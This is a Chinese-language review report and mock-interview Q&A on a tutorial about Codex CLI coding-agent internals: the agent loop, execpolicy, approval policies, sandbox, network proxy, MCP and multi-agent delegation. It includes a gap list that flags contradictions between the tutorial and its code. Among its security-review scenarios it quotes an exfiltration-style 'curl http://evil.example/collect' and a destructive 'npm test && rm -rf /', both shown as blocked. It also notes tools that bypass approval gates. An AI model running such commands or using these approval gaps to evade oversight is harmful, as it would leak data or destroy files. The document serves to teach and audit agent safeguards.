# Codex CLI 工程化教程 · 候选者演练报告（机制级面试视角）

> 演练角色：按本教程学完的求职者（目标岗位：Agent 算法工程师 / Agent 产品经理）。
> 评审口径：只读本教程材料（`word/chapters/*.json`、`mini_codex/*.ts`、`demos/*.mjs`、`outputs/expected/*.json`、`README.md`、`OUTLINE.md`）能否答到机制级深度；对存疑处只读真实源码 `_refs/codex` 核验，不改动任何代码、章节、测试与讲义。
> 核验范围：章节抽读 ≥20 节，覆盖指定清单中的 ch01、ch03、ch04、ch11、ch13、ch16、ch20、ch22、ch25、ch29、ch30、ch31；并对照 mini 源码与关键快照 03/11/13/16/18/20/22/25/26/29/30 逐字段核查。

## 一、演练结论

**教程主干（协议 → 线程 → Loop → 工具 → 治理 → 前端）的字段级契约、成功时序与主流失败路径讲得扎实，可支撑一轮机制级面试；但存在 19 条缺口（必须补 7、应澄清 7、可选 5），其中 7 条必须补的硬缺口会让候选人在跨层时序、审批语义和自相矛盾的结论上直接露馅。**

缺口统计：必须补 7 条（M1–M7），应澄清 7 条（C1–C7），可选 5 条（O1–O5）。

---

## 二、问答记录（15 组）

### Q1. 字段级契约：一个工具处理器能从 ToolContext 拿到哪些副作用入口？ToolOutcome 的字段分别决定什么？

**候选者回答：**
处理器不读全局单例，所有副作用入口都由 ToolContext 注入。ToolContext 字段为 threadId、turnId、callId、cwd、fs（VirtualFS）、sandbox、approvalPolicy、emit（发事件）、requestApproval（挂起审批）、services（network/execPolicy/agents 等服务句柄）。处理器返回 ToolOutcome：success 标记成败；output 是回填给模型的 function_call_output 正文；itemType 决定在线程里记成 command_execution / file_change / tool_result / plan 等哪种 Item；item 携带结构化附加数据（变更列表、计划步骤等）；data 是路由层附加的拦截原因（blockedBy/rule/decision）。上下文由 runtime 装配而不是处理器自取，这样同一个处理器可以在单测里换内存 FS、假事件日志直接驱动。引用：ch12、ch31 字段契约节；`tools.ts` ToolContext/ToolOutcome 接口；`runtime.ts` toolContext 工厂（235–250 行）。

**引用位置：** ch12.json「terms/explain」、ch31.json「字段级契约」、`mini_codex/tools.ts`、`mini_codex/runtime.ts:235-250`。
**缺口标记：** 无。

---

### Q2. 一轮 turn 从 user_input 到 thread_idle，事件与 item 的落地顺序是什么？模型请求在第几步装配？

**候选者回答：**
顺序为：① emit `turn_started`；② UserPromptSubmit 钩子先跑，blocked 则落 error item、置 aborted、发 turn_aborted 与 thread_idle 后返回；未拦截则落 user_message item 并发 item_started/item_completed；③ 进入采样循环：循环开头查中断标记 → 计数与上限检查 → compactor.maybeCompact 查阈值 → context.build 装配系统指令 + 历史投影 + 工具快照 → 构造 ModelRequest → `await` 模型客户端；④ 模型返回后再查一次中断，流式增量转 agent_message_delta/reasoning_delta 事件，addUsage 记账并发 token_count；⑤ 落 reasoning / agent_message item；⑥ 若有工具调用，先落 function_call item，再逐个执行并回填 tool_result item；⑦ 无工具调用即 break；收尾落错误项（failed 时）、跑 Stop 钩子、finishTurn、按终态发 turn_completed/turn_aborted，最后 thread_idle。快照 03 的 secondRequestInputTypes=[message, reasoning, function_call, function_call_output] 证明上一轮的推理、调用与结果都已进入第二次请求历史。引用：ch03 explain；`loop.ts:138-303`；快照 `03_agent_loop.json`。

**引用位置：** ch03.json「explain」、`mini_codex/loop.ts:145-298`、`outputs/expected/03_agent_loop.json`。
**缺口标记：** 无（Stop 钩子是否改写终态见 Q11，属缺口 M2）。

---

### Q3. 一轮模型返回多个工具调用时，loop 是并行还是顺序执行？审批挂起期间，同一轮其余调用处于什么状态？

**候选者回答：**
【部分缺口】在 mini 的主链路 loop 里，工具调用是**顺序**执行的：`runTurn` 用 `for (const call of response.toolCalls)` 逐个 `await executeToolCall`，前一个结果回填后才派发下一个。`ToolRouter.executeBatch`（Promise.all 并发、按序号回填结果数组）是独立批量入口，并没有被 loop 接入；快照 13 的 lesson 也写明「教学版 loop 在一轮内按 for 循环逐个 await（顺序执行），真实并行度由 supports_parallel 与读写锁决定」。关于审批挂起与其余调用的交互：`ApprovalService.ask` 在无 responder 时返回一个挂起 Promise，loop 的 `await executeToolCall` 会被它阻塞，因此同一轮后续工具调用不会被派发；审批被拒绝后，当前调用回 toolError，模型换方案，后续调用仍按顺序进入下一次采样。但教程正文 points/explain/quiz 只讲了 executeBatch 的并发与顺序对齐，**没有把「loop 实际顺序 await、挂起 Promise 阻塞同轮后续调用、批次与挂起的推进语义」讲成一条明确的时序结论**；候选人若被追问「并行批次里一个审批挂起，其余调用是排队还是先跑」，仅凭讲义答不清。

**引用位置：** ch13.json「points/explain/quiz」、`mini_codex/loop.ts:256-276`、`mini_codex/tool_router.ts:89-101`、`mini_codex/approval.ts:188-190`、`outputs/expected/13_tool_router_parallel.json` lesson。
**缺口标记：** 【缺口 M3】跨层时序未在正文讲清（详见第三节 M3）。

---

### Q4. 压缩触发时，pending 的 tool_result 怎么投影？折叠边界上 tool_call 被折进摘要、tool_result 留在尾部时，配对怎么保证完整？

**候选者回答：**
【缺口】教程讲清的部分：压缩项携带 replacedItemIds；buildInput 找最后一条 context_compaction，afterId 取被折叠列表最后一个 id，先放一条 developer 角色的 `<compacted_summary>` 摘要消息，再投影 afterId 之后的尾部 item；二次压缩走 mergeSummaries（objective 旧优先、files/constraints 并集、progress/decisions 去重、nextSteps 取最新）。但投影的配对完整性没有被讨论：`modelInputFromItems` 对带 callId 的结果类 item 直接投影成 function_call_output，不校验前面是否有配对的 function_call；如果 keepRecentItems 把 tool_call 留在前缀折叠区、tool_result 留在尾部，输入里就会出现一条缺配对 function_call 的 function_call_output。另外，压缩发生在每次模型请求前（loop.ts:189），此时上一轮工具结果已回填；教程没有明确这个时序前提，也没有讲「压缩瞬间是否存在尚未回填的 pending 结果、它的投影规则是什么」。真实 codex 的 compaction_replacement 在会话状态锁内做前缀/后缀校验与版本对齐，mini 没有对应保证。

**引用位置：** ch11.json「points/explain/quiz」、ch07.json「历史投影」、`mini_codex/compact.ts:131-164`、`mini_codex/context.ts:108-122`、`mini_codex/thread.ts:236-261`、快照 `11_compaction.json`。
**缺口标记：** 【缺口 M4】跨边界配对与时序前提缺失（详见第三节 M4）。

---

### Q5. execpolicy 判 allow、审批也通过，但网络代理拒绝时，模型最终看到什么？逐项说明 success、输出、退出码与事件。

**候选者回答：**
模型看到的是一次失败的工具执行，而不是命令成功后再自行处理网络错误。链路为：shell 工具处理器先跑 execpolicy（allow/prompt/forbidden），allow 或审批放行后进入 VirtualShell；curl 命令在发起连接前调 NetworkProxy.request，restricted 档先遍历 deniedDomains 再遍历 allowedDomains，未入白名单即拒绝。被拒时 shell 返回 exitCode=7（网络不可达惯例），output 为 `network blocked: <host>`，ToolOutcome.success=false；结果回填成 tool_result 条目并广播 item_completed 事件；模型拿到失败文本后换方案。快照 29 scenarioA step4：execPolicy=prompt、result.success=false、output=`network blocked: evil.example`；快照 18 shell.denied.exitCode=7、output=`network blocked: evil.example`。注意 execPolicy 只是静态预判，真正拦在哪一层要看 result.output 前缀：hook 拦截、execpolicy 禁止、审批拒绝、网络阻断、沙箱拒绝各有独立文案，不合并成一种失败。

**引用位置：** ch18.json「shell 层衔接」、ch29.json「场景 A 第四步」、`mini_codex/network.ts:67-93`、`mini_codex/shell.ts` curl 分支、快照 `18_network_policy.json`、`29_security_review.json` step4。
**缺口标记：** 无。

---

### Q6. execpolicy 未命中任何规则时兜底是什么？复合命令为什么取最严？

**候选者回答：**
mini 实现里单段未命中规则兜底为 **prompt**（升级审批询问），不是 allow；`matchSegment` 在没有 best 规则时返回 `{ decision: 'prompt' }`，快照 16 中 `npm publish`、`curl http://x`、`kubectl apply -f deploy.yaml` 三条未命中命令都是 prompt。复合命令按 `; && || |` 拆段，逐段做最长前缀匹配，再按 DECISION_RANK（forbidden 2 > prompt 1 > allow 0）归并，任一段 forbidden 整条禁止，matchedRule/justification 继承最严段；快照 16 compound `npm test && rm -rf /` 整体 forbidden、matchedRule=forbid_rm_rf。取最严是为了防止模型把高危命令拼在只读命令后面绕过策略。需要提醒：教程 ch29 快照 residualRisks 第三条写成「未命中默认 allow」，与 ch16、源码及快照 16 的 prompt 兜底直接冲突，属必须修正的自相矛盾点（见 M1）。

**引用位置：** ch16.json「points/explain/quiz 兜底」、`mini_codex/execpolicy.ts:156-188`、快照 `16_execpolicy.json` unknown/compound/lesson；矛盾点见 `29_security_review.json` residualRisks[2]。
**缺口标记：** 【关联 M1】结论口径存在自相矛盾。

---

### Q7. execpolicy 的 prompt 决策与审批策略（never/on-request/untrusted）两层叠加时，判定顺序是什么？审批拒绝后模型看到什么？

**候选者回答：**
两层顺序固定：guardedRouter 只对 shell 工具先跑 execpolicy——forbidden 直接回 toolError（blockedBy=execpolicy，带 rule/justification）；prompt 才调 `ctx.requestApproval` 进入审批服务；allow 不经过审批直接进 router.execute。审批服务内部 `approvalModeFor` 判定顺序为：danger-full-access 且 kind=command → auto；policy=never → deny；source=sandbox-bypass 且非 danger-full → ask；再按 untrusted（只读 tool 免问 auto）/on-failure（auto）/on-request（ask）。审批返回非 approved/approved_for_session 时，guardedRouter 回 toolError（blockedBy=approval，带 rule/decision），不触达 shell。快照 29 scenarioD：approvalRecords decision=denied、decidedBy=responder，result=`denied by approval policy: curl http://evil.example/collect`，networkRequestCount=0，证明命令根本没发出网络请求。快照 20 scenarioC never 策略直接 denied、decidedBy=policy、pending=0。

**引用位置：** ch20.json「请求生命周期」、ch29.json「场景 D」、`mini_codex/runtime.ts:189-217`、`mini_codex/approval.ts:44-66`、快照 `20_approval_flow.json` scenarioC、`29_security_review.json` scenarioD。
**缺口标记：** 无（on-failure 档位的真实语义缺口见 Q9/M5）。

---

### Q8. never 策略为什么是拒绝升级而不是自动批准？审批结算为什么要幂等？saved 前缀匹配有什么风险？

**候选者回答：**
never 的语义是「不向人发起审批询问」：凡是需要问的场景，策略层直接判 deny 并把失败返回模型，而不是把命令放过去；若误解成自动批准，never 就变成全放行档位，安全含义完全相反。`approvalModeFor` 在 policy=never 时直接返回 deny，ask 路径里 auto/deny 分支先于 saved 与挂起判定。幂等结算：`settle` 入口先检查 `record.decision !== 'pending'`，已决定直接返回；`resolve` 找不到挂起请求返回 false；重复结算不会二次写 saved、不会重复广播 approval_resolved。并发下多条同主题请求应复用同一审批上下文，而不是登记互相矛盾的待决请求。saved 匹配键：命令取前两个词前缀 startsWith，补丁/工具按路径或命令名等值；approved_for_session 才压入 saved。风险是前缀过宽会把高危变体一并放行（如批准了 `rm -rf /tmp` 前缀，后续 rm -rf 开头的其他目标都可能命中）；记忆只在当前会话有效，跨会话必须重新审批或显式策略固化。

**引用位置：** ch20.json「quiz 1/2」、`mini_codex/approval.ts:69-84, 157-227`、快照 `20_approval_flow.json` scenarioA/saved。
**缺口标记：** 无。

---

### Q9. on-failure 策略在 mini 里怎么落地？命令执行失败后如何重新升级询问审批？

**候选者回答：**
【缺口】按真实 codex 语义，on-failure 是「先执行，失败/越权后再升级询问」；但在 mini 实现里，`approvalModeFor` 对 on-failure 直接返回 auto，不登记审批请求，也没有「执行失败后再回调审批服务升级」的重试/升级回路。源码注释写的是「先执行，失败再问，重试升级由调用方处理」，而调用方（loop/guardedRouter）并没有实现这条升级链。教程 points 与 terms 按真实语义表述（「on-failure 先执行失败再升级」），快照 20 modeTable 里 on-failure 普通命令与只读工具均为 auto，但 quiz 没有明确标注「失败后再升级」在教学版是未实现简化。候选人若被追问「on-failure 第一次失败后审批弹窗什么时候再出现、由谁触发」，仅凭讲义会答不出调用方缺失这一事实。

**引用位置：** ch20.json「points 第 2 条 / terms AskForApproval」、`mini_codex/approval.ts:38, 59-60`、快照 `20_approval_flow.json` modeTable on-failure 行。
**缺口标记：** 【缺口 M5】真实语义与 mini 实现落差未标注（详见第三节 M5）。

---

### Q10. interrupt 为什么是协作式中断？进行中的工具调用会被强行杀掉吗？中断标记在哪里检查？

**候选者回答：**
协作式中断意味着外部不直接终止线程或进程，只由 ThreadManager 把 turn id 加入 aborted 集合；loop 在两个检查点读取 `isAborted(turn.id)`：每轮循环开头，以及模型 `await` 返回之后。命中标记就把 status 置 aborted 并跳出循环，正在执行的工具调用不会被立刻打断，它会跑完再回写结果，清理时机留给 turn 收尾代码。区别于强制取消：强制中断系统调用会留下半截文件状态或未关闭子进程。真实 codex 用 CancellationToken 在 select! 中与采样、工具执行竞速，响应窗口更细，但本质仍是在安全边界停下。若 interrupt 到达时没有 active turn，submit 只返回 note `no active turn`，不影响其他线程；标记在 turn 结束后从 aborted 集合清除，避免污染下一轮。快照 04 interruptThread 结束后 status=aborted、turnCount=1。

**引用位置：** ch04.json「quiz 2」、ch03.json「设计取舍第一点」、`mini_codex/thread_manager.ts` aborted 集合、`mini_codex/loop.ts:177-180, 213-216`、快照 `04_thread_manager.json`。
**缺口标记：** 无。

---

### Q11. Stop 钩子拦截会不会改写这一轮的终态？UserPromptSubmit 与 Stop 两条钩子的终态语义一样吗？

**候选者回答：**
【缺口】两者不一样。UserPromptSubmit 钩子 blocked 时，loop 落 errorItem、`store.finishTurn(..., 'aborted', message)`，发 turn_aborted 与 thread_idle，终态确实被改成 aborted。Stop 钩子 blocked 时，mini 源码只 `events.emit('error', { message: 'stop hook blocked completion: ...' })`，**不改写 status**：finishTurn 仍用原来的 status（completed）落定，随后发 turn_completed。也就是说 Stop 拦截在教学版只是「记下原因、历史已写入，由调用方决定是否续跑」，不是把终态翻成 aborted/failed。但 ch03 quiz 1 的答案把两者打包写成「UserPromptSubmit/Stop 钩子拦截也会改写终态」，points 第 4 条也写「aborted 被中断或钩子拦截」，与源码 loop.ts:287-290 不符。候选人照讲义回答，会在「Stop blocked 后 turn 到底算 completed 还是 aborted」上被挑错。

**引用位置：** ch03.json「points 第 4 条 / quiz 1 答案」、`mini_codex/loop.ts:149-161`（UserPromptSubmit）、`mini_codex/loop.ts:285-293`（Stop 不改 status）。
**缺口标记：** 【缺口 M2】讲义与源码终态口径不符（详见第三节 M2）。

---

### Q12. MCP 客户端握手时序是什么？响应为什么按编号 settle？超时与子进程退出两条失败路径如何结束挂起 Promise？MCP 工具调用过不过审批门禁？

**候选者回答：**
握手序列：子进程拉起 → `initialize`（编号 1）→ `notifications/initialized`（无编号通知，不等应答）→ `tools/list`（编号 2）；随后 listResources（3）、callTool（4）、readResource（5），与快照 22 requests 序列一致。响应必须按 message.id 查 pending 表 settle：JSON-RPC 请求与响应并发交错，子进程处理速度不同会导致乱序到达，按到达顺序弹出会把后一条响应接到前一条 Promise 上；通知帧没有编号，从不进挂起表。失败路径：每条带编号请求入表时挂超时定时器，超时先从表删除并拒绝；子进程退出/close 事件遍历剩余挂起项统一拒绝成服务器意外关闭；close 自身重复调用安全，清定时器、移除 stdout/stderr 监听器并回收子进程。审批门禁部分：真实处理器先解析参数、发开始通知，过审批门禁后才调远端；mini 的 registerMcpTools 处理器内**没有接 requestApproval**，ch22 explain 第三段承认省略了审批门禁，但 quiz 与工具契约没有展开这一省略边界（见 C2）。

**引用位置：** ch22.json「points/explain/quiz 1」、`mini_codex/mcp.ts:157-201, 224-237`、快照 `22_mcp.json` requests 序列。
**缺口标记：** 【关联 C2】MCP 审批门禁省略需在契约处更明确。

---

### Q13. 多代理深度守卫在哪里生效？父代理给 running 子代理发消息后，子代理什么时候能看到？wait_agent 是真阻塞等待吗？

**候选者回答：**
【部分缺口】深度守卫双层生效：AgentManager.spawn 先按父线程深度加一（顶层线程记 0），超过 maxDepth（默认 2，案例压测设 1）抛 `max depth exceeded`；工具层 spawnHandler 捕获异常包成 toolError 失败结果，父 turn 不崩。快照 25 depthGuard.failedToolResult.success=false、output=`max depth exceeded`。消息板与 wait 的语义在 mini 里被简化：sendMessage 只查登记表，不存在或状态非 running 就拒收返回 false，消息 push 进 `record.messages`，**不投递到子线程的模型输入**；wait 直接返回 record，**不阻塞等待**。而且 spawn 内部 `await manager.submit(...)` 等子线程跑完才把 status 置 done，所以 mini 中 spawn 返回时子代理已是 done 状态，不存在一个仍在 running、可接收后续消息的子代理；真实实现区分消息写入、线程投递（send_input）与异步回执，并有线程配额。教程 quiz 3 部分承认「内存追加 + 状态校验」，但 ToolSpec 描述「向已派生的子代理发送一条消息（消息板）」容易被理解成消息会被子代理消费，边界讲得不够硬（见 C3）。

**引用位置：** ch25.json「points 第 4 条 / explain 第三段 / quiz 3」、`mini_codex/agents.ts:74-136, 212-217, 234-244`、快照 `25_subagent.json` messageBoard/depthGuard。
**缺口标记：** 【缺口 C3】消息板/wait 简化语义需澄清（详见第三节 C3）。

---

### Q14. app-server 的 turn/start 为什么先受理、立即回 accepted？请求与通知报文结构有何区别？审批决定通过什么方法回传？

**候选者回答：**
【部分缺口】受理语义：turn/start 拿到 manager.submit 返回的 Promise 后立即回 accepted:true，Promise 挂入 pendingTurns，后台继续推进；settle 用 Promise.allSettled 等已受理轮次结束，终态由调用方从通知流读取。请求/通知二分：请求带 jsonrpc、id、method、params，等待同 id 的 result/error；通知只有 jsonrpc、method、params，无 id、不应答；未知方法 -32601，缺必填参数 -32602，错误按响应体返回、服务端不抛异常。事件桥先回放历史再订阅增量。缺口在于：initialize 能力声明里 `approvals: true`，通知侧有 `approval/requested`，但 mini 方法面没有 inbound 的审批 resolve/decision 方法（方法面只有 initialize、thread/start、thread/list、thread/resume、thread/fork、turn/start、turn/interrupt、thread/compact）；审批决定在 demo 20 是走内部 `manager.submit(approval_decision)` 结算的。教程没有说明「远程前端如何把审批决定回传内核」，也没标注这条链路在教学版是经内部直调、未暴露成 JSON-RPC 方法（见 M6）。

**引用位置：** ch26.json「points 方法面 / quiz 1」、`mini_codex/app_server.ts:181-295`、`mini_codex/runtime.ts:234`、快照 `26_app_server.json` capabilities/notifications。
**缺口标记：** 【缺口 M6】审批回传通道缺失未交代（详见第三节 M6）。

---

### Q15. 配置分层的 provenance 记录什么？managed 层收紧策略后，已经在跑的线程会被改写吗？

**候选者回答：**
【部分缺口】配置按 defaults → user → project → managed 后值覆盖，provenance 记录每个顶层键的来源层（快照 19：model=user、approvalPolicy=managed、sandbox=defaults、mcpServers=project、hooks=managed 等）；unknown config key 进 warnings；allowManagedHooksOnly 只保留托管 hook，非托管 hook 被忽略并记 reason。但配置层到运行时线程的端到端链路在教程里没有打通：runtime.createMiniCodex 用 options 直装审批策略、沙箱、模型与环境上下文，startThread 时把这些快照进 Thread；材料没有说明 managed 层在会话中途收紧后，已在跑/已排队线程的策略是重新读取配置还是沿用启动时快照，也没有讲配置刷新如何触达已存在的 Thread。候选人被追问「配置热更新对活跃线程的生效范围」时，仅凭讲义无法回答（见 C4）。

**引用位置：** ch19.json「lesson/effective/provenance」、`mini_codex/config.ts`、`mini_codex/runtime.ts:99-119, 279-280`、快照 `19_config_layers.json` provenance。
**缺口标记：** 【缺口 C4】配置到运行时的衔接边界未讲清（详见第三节 C4）。

---

## 三、必须补的缺口（会让候选人在面试中露馅）

### M1. execpolicy 未命中兜底口径自相矛盾：快照/章节写「默认 allow」，源码与 ch16 为「默认 prompt」

- **问题：** 未命中任何前缀规则时，决策到底是 allow 还是 prompt？
- **材料现状：** `execpolicy.ts:165` matchSegment 未命中返回 `decision: 'prompt'`；快照 16 unknown `kubectl apply`=prompt、lesson 写明「单段未命中默认 prompt」；ch16 points/explain/quiz 也按 prompt 讲。但快照 `29_security_review.json` residualRisks[2] 写「execpolicy 未命中规则默认 allow，因此不能只靠它」；ch29 points 第 11 条与 explain 第三段也用了「prompt/allow」模糊并列表述。同一教程内三处口径不一致。
- **建议补法：** 统一改为「未命中兜底 prompt（升级审批）」；修正 29 快照 residualRisks 第三条文字与 ch29 points/explain 对应措辞；在 ch16 quiz 2 与 ch29 残余风险处互引，避免两处各说一套。
- **优先级：** 高。安全语义的默认值方向相反（allow 放行 vs prompt 询问），面试官一旦追问兜底取向，候选人答错即露馅。

### M2. Stop 钩子拦截改写终态：讲义与 loop.ts 源码不符

- **问题：** Stop 钩子 blocked 后，这一轮 turn 终态是 completed、aborted 还是 failed？
- **材料现状：** `loop.ts:285-290`：Stop blocked 仅 emit 一条 error 事件，status 变量不变，finishTurn 沿用原 status（completed），随后仍发 turn_completed。UserPromptSubmit blocked（loop.ts:152-160）才置 aborted 并发 turn_aborted。ch03 quiz 1 答案写「UserPromptSubmit/Stop 钩子拦截也会改写终态」，points 第 4 条写「aborted 被中断或钩子拦截」，把两类钩子混为一谈。
- **建议补法：** 在 ch03 区分两条钩子：UserPromptSubmit 拦截 → aborted；Stop 拦截 → 仅记 error 事件、终态不改写（教学版不强制收口）；同步修正 quiz 答案与 points 措辞；如希望 Stop blocked 真的翻终态，应在源码层面改 loop.ts 并补快照断言（但本次评审不改动代码，仅标出不一致）。
- **优先级：** 高。终态分类是 Loop 面试高频点，讲义结论与可定位源码直接冲突。

### M3. 一轮多工具调用的推进语义：loop 顺序 await、审批挂起阻塞同轮后续调用，正文未讲成明确结论

- **问题：** 模型一轮返回 N 个工具调用，loop 是并发还是串行？一个调用挂起审批 Promise 时，其余调用处于什么状态？
- **材料现状：** loop.ts:256-276 为 for 循环逐个 await；executeBatch（tool_router.ts:89-101）是独立并发入口，未接入 loop；approval.ts:188-190 挂起 Promise 会阻塞当前 await。快照 13 lesson 有一句「loop 顺序执行」，但 ch13 points 强调「批量并发」，explain 只讲批次顺序对齐，quiz 未覆盖「挂起期间同轮后续调用是否派发、审批拒绝后其余调用是否还执行」的时序。
- **建议补法：** 在 ch13（或 ch20）补一段明确时序结论：① loop 主链路顺序执行工具调用；② 审批挂起 Promise 阻塞当前调用，同轮后续调用不派发；③ executeBatch 是独立批量入口，真实并行度由 supports_parallel/读写锁决定；④ 补充「批次内一个被拒/挂起，其余调用的推进规则」对照表（mini 现状：顺序阻塞；真实：orchestrator deferred approval 协调）。
- **优先级：** 高。跨层时序（路由并发 × 审批挂起 × Loop 回填）是机制级追问的典型考点。

### M4. 压缩投影的跨边界配对完整性与 pending 结果投影规则缺失

- **问题：** 折叠边界上 tool_call 与 tool_result 被拆散时，模型输入如何保证配对？压缩瞬间 pending 的工具结果怎么投影？
- **材料现状：** context.ts:108-122 按 replacedItemIds 尾部投影；thread.ts:252-256 只要带 callId 就投影 function_call_output，不校验配对 function_call；compact.ts:131-135 按 keepRecentItems 切前缀/尾部，未排除调用-结果配对。ch11/ch07 均未讨论 straddling pair 畸形历史，也未讲压缩检查在工具回填之后的时序前提（loop.ts:189）。
- **建议补法：** ch11 补一小节「投影配对边界」：① 说明 mini 不做配对校验，可能出现孤立 function_call_output；② 说明压缩触发点位于上一轮工具结果回填之后，不存在 pending 结果；③ 对照真实 compaction_replacement 的前缀/后缀锁内校验；④ 可在快照 11 增加一个跨边界配对样本与断言。
- **优先级：** 高。上下文装配与历史一致性是 Agent 算法岗核心追问点。

### M5. on-failure 策略：mini 直接 auto，「失败后再升级审批」回路未实现且未标注为简化

- **问题：** on-failure 第一次执行失败后，审批询问由谁触发、在什么位置升级？
- **材料现状：** approval.ts:59-60 on-failure → auto；注释称「重试升级由调用方处理」，但 loop/guardedRouter 没有失败后回调审批的回路。ch20 points/terms 按真实语义表述，快照 20 modeTable 为 auto，quiz 未标注该落差。
- **建议补法：** 在 ch20 明确写成：教学版 on-failure 等价于 auto，「先执行、失败越权再升级询问」是真实 codex 语义，mini 未实现该重试升级链；补一句真实升级发生在编排层失败重试节点；避免候选人按字面语义在面试上描述一条不存在的链路。
- **优先级：** 高。审批策略四档是必问项，语义与实现落差属于硬伤。

### M6. app-server 审批回传通道：能力声明与通知存在，但无 inbound 审批方法，材料未交代

- **问题：** 前端收到 approval/requested 通知后，通过什么 JSON-RPC 方法把批准/拒绝回传内核？
- **材料现状：** app_server.ts 方法面无 approval/resolve 或 decision 方法；runtime.ts:234 把 approvals.resolve 接到 ThreadManager；demo 20 走内部 manager.submit(approval_decision)。ch26 capabilities.approvals=true、通知 approval/requested 已映射，但 points/quiz 未说明远程前端回传路径在教学版未暴露。
- **建议补法：** ch26 补一条方法面缺口说明：mini 审批决定经内部 ThreadManager.submit(approval_decision) 结算，未注册对应 JSON-RPC 方法；真实 v2 协议有 ExecApproval/PatchApproval 对应请求；若补演示，可加一个 approval/resolve 方法处理器与快照断言。
- **优先级：** 中高。前端协议闭环（请求-通知-回传）被追问概率高，当前「能力=true 但无回传方法」容易被挑刺。

### M7. apply_patch 未接审批门禁，PatchApproval 链路在 mini 缺失且章节未突出

- **问题：** 补丁写文件是否经过审批？ApprovalPrompt.kind='patch' 由谁产生？
- **材料现状：** tool_router.ts:110-128 apply_patch 处理器只过 checkWrite，不调 requestApproval；runtime.ts guardedRouter 审批门禁只包 shell。approval_types.ts 定义了 kind 'patch'，但 mini 链路里没有处理器产生 patch 审批请求。ch14 未提审批门禁，ch20 未列 patch 审批省略。
- **建议补法：** 在 ch14 或 ch20 明确标注：教学版 apply_patch 只做沙箱写准入，PatchApproval 审批门禁省略；真实 codex 有补丁审批决策；与 M6 一并列入「教学版省略的审批面」清单。
- **优先级：** 中高。写文件工具的审批边界是安全复盘题的组成部分。

---

## 四、应该澄清的缺口（易误解，不修正会造成口径偏差）

### C1. execpolicy 只对 shell 工具生效，apply_patch / MCP 不经过命令规则

- **现状：** runtime.ts:191 `if (call.name === 'shell')` 才跑 decideCommand；补丁与 MCP 调用不进 execpolicy。ch16 标题为「命令规则」，但未在章节明确「非 shell 工具不走 execpolicy」。
- **建议：** ch16 边界段补一句适用面；ch30 对照表同步说明 execpolicy 覆盖范围。

### C2. MCP 工具处理器跳过审批门禁（与 M7 同类，跨章节对齐）

- **现状：** mcp.ts:224-237 处理器直接 callTool，无 requestApproval；ch22 explain 第三段口头承认，quiz 与工具契约未展开。
- **建议：** 在 ch22 quiz 或 Terms 中把「审批门禁省略」写成明确边界，与 C1、M7 统一成一张「mini 未接审批门禁的工具清单」。

### C3. 多代理消息板只追加不投递、wait 不阻塞；mini 中不存在可消费消息的 running 子代理

- **现状：** agents.ts sendMessage 仅 push 到 record.messages；wait 直接返回 record；spawn 内 await submit 完成即 done。ch25 quiz 3 部分承认省略双向会话，但 ToolSpec 描述易被理解为消息会被子代理消费。
- **建议：** 明确三条语义：① 消息板是内存追加 + running 校验，不投递线程输入；② wait 不阻塞；③ 真实 send_input/异步回执/线程配额为扩展点；修正 send_message 工具描述措辞。

### C4. 配置分层到运行时线程的端到端衔接：活跃线程是否随 managed 层收紧而变

- **现状：** config.ts 产出 effective 与 provenance；runtime 用 options 直装，startThread 快照进 Thread；中途配置刷新对已存在线程的生效范围未讲。
- **建议：** ch19 补「配置生效边界」：教学版线程策略在 startThread 时快照，配置层变更不回写活跃线程；真实实现的配置热更新与线程重载另作对照。

### C5. 沙箱读边界：mini checkRead 放行系统根目录，ch17 未讲宽松度

- **现状：** sandbox.ts checkRead 放行 /etc /usr /bin /lib /tmp /proc 等系统根；ch29 residualRisks 第一条承认「教学版不限制 cat 读系统文件」，但 ch17 章节未讲 checkRead 的宽松边界。
- **建议：** ch17 补读策略说明：mini 写边界严格、读边界宽松，真实 OS 沙箱同时约束读边界；与 ch29 残余风险互引。

### C6. executeBatch 轨迹 order 回填假设调用序入栈，与就绪序可能错位（代码小缺陷）

- **现状：** tool_router.ts:97-99 用 `trace.length - results.length + order` 回填序号，假设 trace 按调用序入栈；但 execute 内部在处理器就绪后才 push 轨迹。快照 13 trace 中 call_002（闭包序 1）记 order 0、call_003（闭包序 2）记 order 1，序号与就绪序/调用序存在错位。
- **建议：** 讲义标注该回填假设；或在代码层面改为在派发时先占位 trace 条目再回填（本次不改动代码，仅记录）。避免候选人拿快照轨迹顺序解释并发时讲反。

### C7. 二次压缩对旧摘要过时决策的并入无时效淘汰

- **现状：** mergeSummaries 对 progress/decisions 做并集去重，不区分新旧；ch11 quiz 2 提到「旧摘要过时决策可能被带入」，但未说明合并函数无时效淘汰机制。
- **建议：** ch11 补一句：并集合并会保留早期决策，真实实现靠摘要模型重新取舍；教学版确定性抽取不做时效判断，长链路压缩后需人工/评审核对。

---

## 五、最容易被面试官挑刺的 5 节

### 1. ch13 工具路由、并行执行与结果回传

- **原因：** 章节主线讲「批量并发」，但 loop 主链路实为顺序 await（M3）；executeBatch 未接入 Loop；轨迹 order 回填存在就绪序/调用序错位（C6）。候选人容易把「路由层能并发」讲成「Loop 一轮并发派发」，被追问挂起审批与并发互斥时接不住。

### 2. ch20 审批流与权限档案

- **原因：** on-failure 未实现失败再升级回路（M5）；两层审批叠加顺序、saved 前缀风险虽讲清，但 patch/MCP 审批门禁省略（M7/C2）未在本章收口；审批挂起与同轮工具调用的推进关系（M3）挂在本章边界却未展开。审批四档 + 决策来源是必问模块，缺口最集中。

### 3. ch11 Compaction：摘要、替换历史与二次压缩

- **原因：** 投影配对完整性与 pending 结果规则缺失（M4）；二次压缩旧摘要污染只在 quiz 口头提及，合并函数时效行为未讲（C7）。上下文压缩是 Agent 算法岗高频深挖点，straddling pair、摘要预算、尾部保留策略都可能被追问。

### 4. ch29 安全复盘（提示注入全链路回放）

- **原因：** 残余风险第三条「默认 allow」与 ch16/源码 prompt 兜底直接冲突（M1）；读边界宽松只在残余风险提及，ch17 未呼应（C5）；五层回放证据字段讲得好，但兜底默认值这一安全结论自相矛盾，最容易被安全方向面试官当场核对。

### 5. ch25 多代理与委派

- **原因：** 消息板不投递、wait 不阻塞、running 态子代理在 mini 中不可消费消息（C3）；深度守卫双层兜底讲得清楚，但父子通信语义与真实 send_input 差距较大，工具描述措辞易误导。被追问「子代理运行中收到后续消息何时生效」时容易答错。

> 备选高风险章节：ch03（Stop 钩子终态口径 M2）、ch26（审批回传通道 M6）。

---

## 六、可选的改进建议（锦上添花）

### O1. 补一张工具失败/审批/沙箱/网络四类错误文案前缀速查表

